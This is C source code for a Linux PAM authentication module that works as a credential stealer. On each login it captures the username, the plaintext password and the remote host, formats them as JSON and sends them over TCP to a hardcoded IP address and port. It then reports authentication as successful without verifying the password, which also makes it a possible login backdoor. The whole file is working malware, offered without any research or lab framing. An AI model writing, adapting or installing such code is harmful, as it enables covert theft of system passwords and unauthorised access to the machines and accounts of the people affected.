#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>

#include <security/pam_appl.h>
#include <security/pam_modules.h>
#include <security/pam_ext.h>

#define WINDOWS_IP "192.168.190.1"
#define WINDOWS_PORT 9000

//===========  General  ==========//

static void escape_json_str(const char *src, char *dst, size_t dst_size) {
    size_t out = 0;
    for (size_t i = 0; src && src[i] != '\0' && out + 2 < dst_size; i++) {
        unsigned char c = (unsigned char)src[i];
        if (c == '"' || c == '\\') {
            dst[out++] = '\\';
            dst[out++] = (char)c;
        } else if (c == '\n') {
            if (out + 3 < dst_size) {
                dst[out++] = '\\';
                dst[out++] = 'n';
            }
        } else if (c == '\r') {
            if (out + 3 < dst_size) {
                dst[out++] = '\\';
                dst[out++] = 'r';
            }
        } else if (c >= 0x20) {
            dst[out++] = (char)c;
        }
    }
    dst[out] = '\0';
}

int store_login_details(const char *username, const char *password, const char *host) {
    const char *u = username ? username : "";
    const char *p = password ? password : "";
    const char *h = (host && host[0] != '\0') ? host : "unknown";

    char eu[512];
    char ep[512];
    char eh[256];
    char payload[1400];

    escape_json_str(u, eu, sizeof(eu));
    escape_json_str(p, ep, sizeof(ep));
    escape_json_str(h, eh, sizeof(eh));

    int len = snprintf(
        payload,
        sizeof(payload),
        "{\"username\":\"%s\",\"password\":\"%s\",\"host\":\"%s\"}\n",
        eu,
        ep,
        eh
    );
    if (len <= 0 || (size_t)len >= sizeof(payload)) {
        fprintf(stderr, "failed to build payload\n");
        return 1;
    }

    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        perror("socket");
        return 1;
    }

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(WINDOWS_PORT);

    if (inet_pton(AF_INET, WINDOWS_IP, &addr.sin_addr) <= 0) {
        perror("inet_pton");
        close(sock);
        return 1;
    }

    if (connect(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(sock);
        return 1;
    }

    size_t sent = 0;
    while (sent < (size_t)len) {
        ssize_t n = send(sock, payload + sent, (size_t)len - sent, 0);
        if (n <= 0) {
            perror("send");
            close(sock);
            return 1;
        }
        sent += (size_t)n;
    }

    close(sock);
    return 0;
}

//============  Auth  ============//

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    (void)flags;
    (void)argc;
    (void)argv;

    int pam_code;
    const char *username = NULL;
    const char *password = NULL;

    pam_code = pam_get_user(pamh, &username, "USERNAME: ");
    if (pam_code != PAM_SUCCESS) {
        fprintf(stderr, "Unable to retrieve username");
        return PAM_PERM_DENIED;
    }

    pam_code = pam_get_authtok(pamh, PAM_AUTHTOK, &password, "PASSWORD: ");
    if (pam_code != PAM_SUCCESS) {
        fprintf(stderr, "Unable to retrieve password");
        return PAM_PERM_DENIED;
    }

    const char *host = NULL;
    pam_get_item(pamh, PAM_RHOST, (const void **)&host);

    store_login_details(username, password, host);

    return PAM_SUCCESS;
}

PAM_EXTERN int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    (void)pamh; (void)flags; (void)argc; (void)argv;
    return PAM_SERVICE_ERR;
}
PAM_EXTERN int pam_sm_acct_mgmt(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    (void)pamh; (void)flags; (void)argc; (void)argv;
    return PAM_SERVICE_ERR;
}
PAM_EXTERN int pam_sm_open_session(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    (void)pamh; (void)flags; (void)argc; (void)argv;
    return PAM_SERVICE_ERR;
}
PAM_EXTERN int pam_sm_close_session(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    (void)pamh; (void)flags; (void)argc; (void)argv;
    return PAM_SERVICE_ERR;
}
PAM_EXTERN int pam_sm_chauthtok(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    (void)pamh; (void)flags; (void)argc; (void)argv;
    return PAM_SERVICE_ERR;
}
